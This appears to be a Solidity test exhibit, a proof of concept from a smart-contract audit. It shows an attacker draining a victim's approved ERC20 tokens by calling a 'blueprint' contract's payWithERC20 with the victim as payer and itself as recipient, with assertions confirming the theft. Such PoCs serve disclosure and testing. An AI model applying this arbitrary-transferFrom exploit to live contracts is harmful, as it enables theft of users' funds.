// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_277_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = vm.addr(0xCAFE);
        address attacker = vm.addr(0xB0B);
        uint256 amount = 1000 ether;

        mockToken.mint(victim, amount);

        vm.prank(victim);
        mockToken.approve(address(blueprint), amount);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 1, victim, attacker);

        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), amount - 1, victim, attacker);

        assertEq(mockToken.balanceOf(victim), 0, "victim not drained");
        assertEq(mockToken.balanceOf(attacker), amount, "attacker did not gain");
    }
}
